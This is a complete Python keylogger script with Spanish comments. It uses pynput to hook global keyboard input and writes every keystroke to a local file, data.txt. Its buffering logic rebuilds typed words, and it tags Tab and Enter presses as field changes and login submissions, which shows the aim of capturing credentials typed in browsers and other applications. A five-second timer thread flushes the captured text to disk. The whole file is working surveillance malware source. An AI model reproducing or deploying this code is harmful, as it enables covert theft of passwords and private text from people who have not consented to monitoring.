from pynput import keyboard
import logging
import os
import sys
import threading
import time

# 1. Configuración de la ruta y el archivo
carpeta_log = 'C:\\servidor_prueba2'
file_log = os.path.join(carpeta_log, 'data.txt')

if not os.path.exists(carpeta_log):
    os.makedirs(carpeta_log)

# Configuración del registro
logging.basicConfig(
    filename=file_log, 
    level=logging.DEBUG, 
    format='[%(asctime)s] -> %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S',
    encoding='utf-8'
)

buffer_texto = ""
bloqueo_memoria = threading.Lock()
ejecutando = True

def vaciado_temporal_automatico():
    """Vaciado de respaldo cada 5 segundos si el buffer contiene texto."""
    global buffer_texto, ejecutando
    while ejecutando:
        time.sleep(5)
        with bloqueo_memoria:
            if buffer_texto.strip():
                logging.log(logging.DEBUG, f"{buffer_texto} [VACIADO TEMPORAL]")
                buffer_texto = ""

def OnKeyboardEvent(key):
    global buffer_texto
    try:
        caracter = None
        
        # 1. Intentar capturar si es un carácter directo estándar
        if hasattr(key, 'char') and key.char is not None:
            caracter = key.char
            
        # 2. Traducción técnica para códigos numéricos de hardware (como <97>, <98>)
        elif hasattr(key, 'vk') and key.vk is not None:
            # Si es del bloque numérico (Numpad 0-9 usualmente rango 96-105)
            if 96 <= key.vk <= 105:
                caracter = str(key.vk - 96)
            # Si son teclas alfanuméricas mapeadas de forma virtual (A-Z)
            elif 65 <= key.vk <= 90:
                caracter = chr(key.vk).lower()
            # Si son números de la fila superior (0-9 usualmente rango 48-57)
            elif 48 <= key.vk <= 57:
                caracter = chr(key.vk)

        with bloqueo_memoria:
            if caracter:
                buffer_texto += caracter
                
            elif key == keyboard.Key.space:
                if buffer_texto.strip():
                    logging.log(logging.DEBUG, buffer_texto)
                buffer_texto = "" 
                
            elif key == keyboard.Key.enter:
                if buffer_texto.strip():
                    logging.log(logging.DEBUG, buffer_texto)
                logging.log(logging.DEBUG, "[ENTER/INICIO SESION]")
                buffer_texto = ""
                
            elif key == keyboard.Key.tab:
                if buffer_texto.strip():
                    logging.log(logging.DEBUG, buffer_texto)
                logging.log(logging.DEBUG, "[TAB - CAMBIO DE CAMPO]")
                buffer_texto = ""
                
            elif key == keyboard.Key.backspace:
                if len(buffer_texto) > 0:
                    buffer_texto = buffer_texto[:-1]
    except Exception as e:
        pass

# 3. Inicialización de componentes asíncronos
hilo_temporizador = threading.Thread(target=vaciado_temporal_automatico, daemon=True)
hilo_temporizador.start()

hooks_manager = keyboard.Listener(on_press=OnKeyboardEvent)
hooks_manager.start()

print("Ejecutando versión final adaptada al hardware...")
print("Escribe datos en el Bloc de Notas o navegador y verifica 'data.txt'.")

try:
    hooks_manager.join()
except KeyboardInterrupt:
    ejecutando = False
    print("\nMonitoreo finalizado por el usuario.")
    sys.exit()
